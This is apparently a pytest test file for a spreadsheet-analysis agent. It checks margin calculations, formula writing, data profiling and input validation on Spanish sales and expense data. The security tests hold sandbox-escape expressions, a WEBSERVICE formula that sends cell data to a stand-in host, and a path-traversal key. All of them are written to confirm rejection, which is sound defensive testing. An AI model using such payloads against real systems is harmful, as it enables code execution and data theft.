import io

import pandas as pd
import pytest
from openpyxl import load_workbook

from sheets_agent import app, pipeline
from sheets_agent.engine import PlanError, evaluate, read_workbook, validate_expr
from sheets_agent.schemas import Answer, Formula

from .conftest import GASTOS, PLANS, Q_CATEGORIA, Q_GASTOS, Q_MARGEN, Q_TOP, SAMPLE, VENTAS, make_llm


def _expected_margin():
    df = pd.read_excel(SAMPLE / VENTAS, sheet_name="Ventas").drop_duplicates()
    cost = df["costo_unitario"].map(lambda v: float(str(v).replace(",", "")))
    df["margen"] = df["cantidad"] * (df["precio_unitario"] - cost)
    return df.groupby("region")["margen"].sum()


def test_margin_by_region_matches_independent_calculation(store):
    out = app.run_analyze({"key": VENTAS, "question": Q_MARGEN}, store, make_llm())
    exp = _expected_margin()
    got = {r["region"]: r["margen"] for r in out["preview"]}
    assert got == pytest.approx(exp.to_dict())
    assert out["verified"] and out["retries"] == []
    wb = load_workbook(io.BytesIO(store.get(out["workbook"])))
    assert wb.sheetnames[:2] == ["Ventas", "Productos"]  # original intacto dentro de la copia
    assert "Margen por región" in wb.sheetnames and wb["Margen por región"]._charts
    assert store.get(VENTAS) == (SAMPLE / VENTAS).read_bytes()


def test_top_join_and_csv(store):
    top = app.run_analyze({"key": VENTAS, "question": Q_TOP}, store, make_llm())
    assert top["rows"] == 3 and top["preview"][0]["unidades"] >= top["preview"][1]["unidades"]
    cat = app.run_analyze({"key": VENTAS, "question": Q_CATEGORIA}, store, make_llm())
    assert {r["categoria"] for r in cat["preview"]} == {"Redes", "Equipos", "Software", "Servicios"}
    g = app.run_analyze({"key": GASTOS, "question": Q_GASTOS}, store, make_llm())
    exp = pd.read_csv(SAMPLE / GASTOS).query("departamento == 'TI'").groupby("concepto")["monto"].sum()
    assert {r["concepto"]: r["total"] for r in g["preview"]} == pytest.approx(exp.to_dict())


def test_plan_error_triggers_one_correction(store):
    llm = make_llm()
    bad = {"steps": [{"op": "load", "sheet": "Ventas"}, {"op": "group", "by": ["zona"], "aggs": [{"column": "cantidad", "func": "sum", "alias": "u"}]}],
           "output_name": "x"}
    queue = [bad, PLANS[Q_TOP]]
    llm.on_json("Plan", lambda s, u: queue.pop(0))
    out = app.run_analyze({"key": VENTAS, "question": Q_TOP}, store, llm)
    assert len(out["retries"]) == 1 and "zona" in out["retries"][0]
    assert "zona" in [c for c in llm.calls if c["schema"] == "Plan"][1]["user"]


def test_unsupported_number_in_answer_is_flagged():
    df = pd.DataFrame({"region": ["Este"], "margen": [3722600.0]})
    assert pipeline.verify_answer(Answer(answer="Este ganó 3,722,600."), df, "q") == []
    assert pipeline.verify_answer(Answer(answer="Este ganó 4,100,000."), df, "q") == ["4100000"]


@pytest.mark.parametrize("expr", ["__import__('os').system('ls')", "col('a').__class__", "(lambda: 1)()", "open('x')", "[x for x in col('a')]"])
def test_expression_sandbox_rejects(expr):
    with pytest.raises(PlanError):
        validate_expr(expr)


def test_expression_evaluator():
    df = pd.DataFrame({"a": [1, 2, 3], "b": ["x", "y", "x"]})
    assert evaluate("col('a') * 2 + 1", df).tolist() == [3, 5, 7]
    assert evaluate("(col('a') > 1) and (col('b') == 'x')", df).tolist() == [False, False, True]
    assert evaluate("col('b') in ['y']", df).tolist() == [False, True, False]


def test_formula_written_and_filled_down(store):
    out = app.run_formula({"key": VENTAS, "sheet": "Ventas", "question": "margen por fila"}, store, make_llm())
    assert out["problems"] == [] and out["formula"] == "=D2*(E2-F2)"
    ws = load_workbook(io.BytesIO(store.get(out["workbook"])))["Ventas"]
    assert ws["I2"].value == "=D2*(E2-F2)" and ws["I404"].value == "=D404*(E404-F404)"


def test_formula_validation_blocks_dangerous_functions():
    sheets = read_workbook((SAMPLE / VENTAS).read_bytes(), "ventas.xlsx")
    bad = Formula(formula='=WEBSERVICE("https://x.example/?d="&H2)', target_cell="I2", explanation="")
    assert any("WEBSERVICE" in p for p in pipeline.validate_formula(bad, "Ventas", sheets))
    ext = Formula(formula="=SUM('[otro.xlsx]Hoja1'!A1:A3)", target_cell="I2", explanation="")
    assert pipeline.validate_formula(ext, "Ventas", sheets)
    ok = Formula(formula="=XLOOKUP(C2,Productos!A:A,Productos!B:B)", target_cell="I2", explanation="")
    assert pipeline.validate_formula(ok, "Ventas", sheets) == []


def test_profile_reports_quality_and_redacts_pii(store):
    prof = app.run_profile({"key": VENTAS}, store)["sheets"][0]
    assert any("costo_unitario" in i for i in prof["issues"]) and any("duplicadas" in i for i in prof["issues"])
    email = next(c for c in prof["columns"] if c["name"] == "cliente_email")
    assert all("@" not in s for s in email["sample"])


def test_key_validation(store):
    with pytest.raises(ValueError):
        app.run_profile({"key": "../secreto.xlsx"}, store)
